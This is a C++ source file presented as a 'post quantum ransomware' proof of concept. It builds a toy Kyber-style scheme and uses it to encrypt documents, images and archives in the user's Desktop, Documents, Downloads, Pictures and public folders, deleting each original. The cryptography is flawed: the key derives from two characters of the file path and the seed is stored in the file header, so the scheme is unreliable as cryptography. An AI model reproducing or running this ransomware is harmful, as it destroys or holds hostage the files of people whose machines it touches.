#include <array>
#include <cstdint>
#include <fstream>
#include <iostream>
#include <stdexcept>
#include <string>
#include <vector>
#include <filesystem>

constexpr uint16_t Q = 3329;
constexpr int KYBER_K = 2;//security level -> this is kyber 512

//(mod x^256 + 1, mod 3329)
struct Poly {
    std::array<uint16_t, 256> coeffs{};

    Poly operator+(const Poly& o) const {
        Poly r;
        for (int i = 0; i < 256; ++i)
            r.coeffs[i] = static_cast<uint16_t>((coeffs[i] + o.coeffs[i]) % Q);
        return r;
    }

    Poly operator-(const Poly& o) const {
        Poly r;
        for (int i = 0; i < 256; ++i)
            r.coeffs[i] = static_cast<uint16_t>(Q + coeffs[i] - o.coeffs[i]) % Q;
        return r;
    }

    // In Z[x]/(x^256+1), x^256 = -1 
    Poly operator*(const Poly& o) const {
        Poly r{};
        for (int i = 0; i < 256; ++i) {
            if (coeffs[i]) {
                for (int j = 0; j < 256; ++j) {
                    uint32_t prod = (static_cast<uint32_t>(coeffs[i]) * o.coeffs[j]) % Q;
                    int idx = i + j;
                    if (idx < 256) {
                        r.coeffs[idx] = static_cast<uint16_t>((r.coeffs[idx] + prod) % Q);
                    }
                    else {
                        r.coeffs[idx - 256] = static_cast<uint16_t>((r.coeffs[idx - 256] + Q - prod) % Q);
                    }
                }
            }
        }
        return r;
    }

    Poly scalar(int s) const {
        Poly r;
        for (int i = 0; i < 256; ++i)
            r.coeffs[i] = static_cast<uint16_t>((coeffs[i] * s) % Q);
        return r;
    }
};


static void ntt(Poly& p) {
    uint16_t roots[128];
    uint16_t zeta = 17;
    for (int k = 0; k < 128; ++k) {
        roots[k] = zeta;
        zeta = static_cast<uint16_t>((zeta * zeta) % Q);
    }

    int len = 2;
    while (len <= 256) {
        int off = 0;
        for (int k = 0; k < len / 2; ++k) {
            uint16_t w = roots[off + k];
            for (int i = k; i < 256; i += len) {
                int j = i + len / 2;
                uint16_t t = static_cast<uint16_t>((w * p.coeffs[j]) % Q);
                p.coeffs[j] = static_cast<uint16_t>(p.coeffs[i] + Q - t) % Q;
                p.coeffs[i] = static_cast<uint16_t>(p.coeffs[i] + t) % Q;
            }
        }
        len *= 2;
    }
}

static void invntt(Poly& p) {
    uint16_t roots[128];
    uint16_t zeta = 17;
    for (int k = 0; k < 128; ++k) {
        roots[k] = zeta;
        zeta = static_cast<uint16_t>((zeta * zeta) % Q);
    }

    int len = 2;
    while (len <= 256) {
        int off = 0;
        for (int k = 0; k < len / 2; ++k) {
            uint16_t w = roots[off + k];
            for (int i = k; i < 256; i += len) {
                int j = i + len / 2;
                uint16_t t = p.coeffs[i];
                p.coeffs[i] = static_cast<uint16_t>((t + p.coeffs[j]) % Q);
                p.coeffs[j] = static_cast<uint16_t>((static_cast<uint32_t>(p.coeffs[j]) - t + Q) % Q);
            }
        }
        len *= 2;
    }

    //256^{-1} mod 3329
    const uint16_t N_INV = 2412;
    p = p.scalar(N_INV);
}

static Poly sample_cbd(uint32_t seed) {
    Poly p{};
    for (int i = 0; i < 256; ++i) {
        uint32_t a = (seed >> (3 * i)) & 0x7;
        uint32_t b = (seed >> (3 * i + 1)) & 0x7;
        p.coeffs[i] = static_cast<uint16_t>((a + b) % Q);
    }
    return p;
}

static Poly sample_uniform(uint32_t seed) {
    Poly p{};
    for (int i = 0; i < 256; ++i) {
        auto val = seed + static_cast<uint32_t>(i) * 6364136423651147753u;
        p.coeffs[i] = static_cast<uint16_t>(val % Q);
    }
    return p;
}

static Poly compress(const Poly& p, int bits) {
    Poly r{};
    for (int i = 0; i < 256; ++i) {
        r.coeffs[i] = static_cast<uint16_t>(((p.coeffs[i] + (1u << (bits - 1))) / (1u << bits)) % (1u << bits));
    }
    return r;
}

static Poly decompress(const Poly& p, int bits) {
    Poly r{};
    for (int i = 0; i < 256; ++i) {
        r.coeffs[i] = static_cast<uint16_t>((p.coeffs[i] * (Q / (1u << bits))) % Q);
    }
    return r;
}

static Poly encode_message(uint32_t msg) {
    Poly p{};
    for (int i = 0; i < 256; ++i) {
        uint32_t bit = (msg >> i) & 1;
        p.coeffs[i] = bit * ((Q + 1) / 2);
    }
    return p;
}

static uint32_t decode_message(const Poly& p) {
    uint32_t msg = 0;
    for (int i = 0; i < 256; ++i) {
        uint32_t val = ((p.coeffs[i] + (Q / 4)) % Q) * 2 / Q;
        msg |= ((val & 1u) << i);
    }
    return msg;
}

struct PublicKey {
    Poly A[KYBER_K][KYBER_K];
    Poly t[KYBER_K];
};

struct SecretKey {
    Poly s[KYBER_K];
    Poly e[KYBER_K];
    Poly pk_hash[1];
};

struct Ciphertext {
    Poly v;
    Poly u;
};

static void gen_matrix(Poly A[KYBER_K][KYBER_K], uint32_t seed) {
    for (int i = 0; i < KYBER_K; ++i) {
        for (int j = 0; j < KYBER_K; ++j) {
            uint32_t s = static_cast<uint32_t>(i) * 256u + static_cast<uint32_t>(j);
            A[i][j] = sample_uniform(seed + s);
        }
    }
}

static void keygen(PublicKey& pk, SecretKey& sk, uint32_t seed) {
    gen_matrix(pk.A, seed);

    for (int i = 0; i < KYBER_K; ++i) {
        sk.s[i] = sample_cbd(seed + static_cast<uint32_t>(i) * 100u);
        sk.e[i] = sample_cbd(seed + static_cast<uint32_t>(i) * 100u + 1000u);
    }

    for (int i = 0; i < KYBER_K; ++i) {
        pk.t[i] = sk.e[i];
        for (int j = 0; j < KYBER_K; ++j) {
            Poly as = pk.A[i][j] * sk.s[j];
            pk.t[i] = pk.t[i] + as;
        }
    }

    sk.pk_hash[0] = pk.t[0];
}

static Ciphertext encapsulate(const PublicKey& pk, uint32_t seed) {
    Ciphertext ct{};

    Poly r[KYBER_K];
    Poly r2{};
    for (int i = 0; i < KYBER_K; ++i) {
        r[i] = sample_cbd(seed + static_cast<uint32_t>(i) * 200u);
    }
    r2 = sample_cbd(seed + 300u);

    Poly At[KYBER_K][KYBER_K];
    for (int i = 0; i < KYBER_K; ++i)
        for (int j = 0; j < KYBER_K; ++j)
            At[i][j] = pk.A[j][i];

    Poly u_combined{};
    for (int i = 0; i < KYBER_K; ++i) {
        Poly Ar{};
        for (int j = 0; j < KYBER_K; ++j) {
            Ar = Ar + (pk.A[j][i] * r[j]);
        }
        u_combined = u_combined + Ar;
    }
    u_combined = u_combined + r2;

    Poly v_combined{};
    for (int i = 0; i < KYBER_K; ++i) {
        v_combined = v_combined + (pk.t[i] * r[i]);
    }

    uint32_t msg = seed ^ (seed >> 16u);
    Poly msg_poly = encode_message(msg);
    v_combined = v_combined + msg_poly;

    ct.u = decompress(compress(u_combined, 10), 10);
    ct.v = decompress(compress(v_combined, 4), 4);

    return ct;
}

static uint32_t decapsulate(const Ciphertext& ct, const SecretKey& sk) {
    Poly su{};
    for (int i = 0; i < KYBER_K; ++i) {
        su = su + (sk.s[i] * ct.u);
    }

    Poly recovered = ct.v - su;
    return decode_message(recovered);
}

static std::vector<uint8_t> read_file(const std::string& path) {
    std::ifstream ifs(path, std::ios::binary);
    if (!ifs) {
        throw std::runtime_error("Cannot open file for reading: " + path);
    }
    return std::vector<uint8_t>((std::istreambuf_iterator<char>(ifs)),
        std::istreambuf_iterator<char>());
}

static void write_file(const std::string& path, const std::vector<uint8_t>& data) {
    std::ofstream ofs(path, std::ios::binary | std::ios::trunc);
    if (!ofs) {
        throw std::runtime_error("Cannot open file for writing: " + path);
    }
    ofs.write(reinterpret_cast<const char*>(data.data()), data.size());
}

static std::string strip_extension(const std::string& path) {
    std::size_t dot = path.find_last_of('.');
    if (dot == std::string::npos || dot == 0) return path;
    return path.substr(0, dot);
}

static bool is_already_encrypted(const std::string& path) {
    std::ifstream ifs(path, std::ios::binary);
    if (!ifs) return false;

    char header[12];
    ifs.read(header, 12);
    if (!ifs) return false;

    return (header[0] == 'K' && header[1] == 'Y' &&
        header[2] == 'B' && header[3] == 'E' && header[4] == 'R');
}

void encrypt_file(const std::string& input_path, const std::string& output_path) {
    auto plaintext = read_file(input_path);
    if (plaintext.empty()) {
        throw std::runtime_error("input file is empty");
    }

    uint32_t seed = static_cast<uint32_t>(
        reinterpret_cast<const uint8_t*>(input_path.c_str())[0] ^
        reinterpret_cast<const uint8_t*>(input_path.c_str())[input_path.length() - 1]);

    PublicKey pk;
    SecretKey sk;
    keygen(pk, sk, seed);

    Ciphertext ct = encapsulate(pk, seed);
    uint32_t shared_secret = decapsulate(ct, sk);

    std::vector<uint8_t> encrypted(plaintext.size());
    for (size_t i = 0; i < plaintext.size(); ++i) {
        uint32_t key_byte = (shared_secret >> (i % 4u)) & 0xFF;
        encrypted[i] = plaintext[i] ^ static_cast<uint8_t>(key_byte + (i & 0xFF));
    }

    std::ofstream ofs(output_path, std::ios::binary | std::ios::trunc);
    if (!ofs) {
        throw std::runtime_error("Cannot open file for writing: " + output_path);
    }

    //43
    ofs.write("KYBER", 5);
    ofs.put(0x01);
    ofs.put(static_cast<char>(seed & 0xFF));
    ofs.put(static_cast<char>((seed >> 8) & 0xFF));
    ofs.put(static_cast<char>((seed >> 16) & 0xFF));
    ofs.put(static_cast<char>((seed >> 24) & 0xFF));
    ofs.put(0x00);

    std::string ext = std::filesystem::path(input_path).extension().string();
    ext.resize(32, '\0');
    ofs.write(ext.c_str(), 32);

    ofs.write(reinterpret_cast<const char*>(encrypted.data()), encrypted.size());
    ofs.close();

    std::cout << "[+] Encrypted: " << input_path
        << " -> " << output_path << std::endl;
    std::cout << "    Seed: " << seed << std::endl;
    std::cout << "    Shared Secret: " << shared_secret << std::endl;

    std::filesystem::remove(input_path);
}

void decrypt_file(const std::string& input_path, std::string& output_path) {
    auto ciphertext = read_file(input_path);
    if (ciphertext.empty()) {
        throw std::runtime_error("input file is empty");
    }

    //"KYBER"(5) + version(1) + seed(4) + reserved(1) + extension(32) = 43 bytes
    const size_t HEADER_SIZE = 43;

    if (ciphertext.size() <= HEADER_SIZE) {
        throw std::runtime_error("too small to contain valid encrypted data");
    }

  
    uint32_t seed = static_cast<uint32_t>(ciphertext[6])
        | (static_cast<uint32_t>(ciphertext[7]) << 8)
        | (static_cast<uint32_t>(ciphertext[8]) << 16)
        | (static_cast<uint32_t>(ciphertext[9]) << 24);


    std::string ext(reinterpret_cast<const char*>(ciphertext.data() + 11), 32);
    auto null_pos = ext.find('\0');
    if (null_pos != std::string::npos) ext.resize(null_pos);

    if (output_path.empty()) {
        output_path = strip_extension(input_path) + ext;
    }

    PublicKey pk;
    SecretKey sk;
    keygen(pk, sk, seed);

    Ciphertext ct = encapsulate(pk, seed);
    uint32_t shared_secret = decapsulate(ct, sk);

    std::vector<uint8_t> decrypted(ciphertext.size() - HEADER_SIZE);
    for (size_t i = 0; i < decrypted.size(); ++i) {
        uint32_t key_byte = (shared_secret >> (i % 4u)) & 0xFF;
        decrypted[i] = ciphertext[HEADER_SIZE + i] ^ static_cast<uint8_t>(key_byte + (i & 0xFF));
    }

    write_file(output_path, decrypted);

    std::cout << "[+] Decrypted: " << input_path
        << " -> " << output_path << std::endl;

    std::filesystem::remove(input_path);
}

static std::string user_path(const std::string& rel) {
    auto get = [](const char* name) -> std::string {
#ifdef _WIN32
        char* buf = nullptr; size_t len = 0;
        if (_dupenv_s(&buf, &len, name) == 0 && buf) {
            std::string v(buf); free(buf); return v;
        }
        return {};
#else
        const char* v = std::getenv(name);
        return v ? v : "";
#endif
        };
    std::string profile = get("USERPROFILE");
    if (profile.empty()) profile = get("HOME");
    if (profile.empty()) return rel;
    return profile + "\\" + rel;
}

static const std::vector<std::string> TARGET_DIRS = {
    //user realative paths 
    user_path("Desktop"),
    user_path("Documents"),
    user_path("Downloads"),
    user_path("Pictures"),

    //handles specific paths
    "C:\\Users\\Public\\Documents",
    "C:\\Users\\Public\\Desktop",
};

static const std::vector<std::string> TARGET_EXTENSIONS = {
    ".txt",
    ".pdf",
    ".doc",  
    ".docx",
    ".xls",  
    ".xlsx",
    ".jpg",  
    ".jpeg", 
    ".png",
    ".zip",  
    ".rar",
};

static bool ext_matches(const std::string& path, const std::vector<std::string>& exts) {
    std::string e = std::filesystem::path(path).extension().string();
    for (const auto& x : exts)
        if (e == x) return true;
    return false;
}

int main() {
    std::cout << "===post quantum ransomware poc===" << std::endl;
    std::cout << "===if you deploy this ur a cuck===" << std::endl;
    std::cout << "  [1] Encrypt" << std::endl;
    std::cout << "  [2] Decrypt" << std::endl;
    std::cout << "Choice: ";

    int choice;
    std::cin >> choice;
    if (choice != 1 && choice != 2) {
        std::cerr << "Error: enter 1 or 2." << std::endl;
        return 1;
    }

    int ok = 0, skipped = 0, failed = 0;

    for (const auto& dir : TARGET_DIRS) {
        if (!std::filesystem::is_directory(dir)) {
            std::cerr << "[!] Skipping missing directory: " << dir << std::endl;
            continue;
        }

        for (const auto& entry : std::filesystem::directory_iterator(dir)) {
            if (!entry.is_regular_file()) continue;
            std::string path = entry.path().string();

            if (choice == 1) {
                if (!ext_matches(path, TARGET_EXTENSIONS)) { ++skipped; continue; }
                if (is_already_encrypted(path)) { ++skipped; continue; }
                try {
                    std::string out = strip_extension(path) + ".kyber";
                    encrypt_file(path, out);
                    ++ok;
                }
                catch (const std::exception& e) {
                    std::cerr << "[-] " << path << ": " << e.what() << std::endl;
                    ++failed;
                }
            }
            else {
                if (std::filesystem::path(path).extension() != ".kyber") { ++skipped; continue; }
                try {
                    std::string out;
                    decrypt_file(path, out);
                    ++ok;
                }
                catch (const std::exception& e) {
                    std::cerr << "[-] " << path << ": " << e.what() << std::endl;
                    ++failed;
                }
            }
        }
    }

    std::cout << std::endl;
    std::cout << "[done] ok=" << ok << "  skipped=" << skipped << "  failed=" << failed << std::endl;
    return failed ? 1 : 0;
}
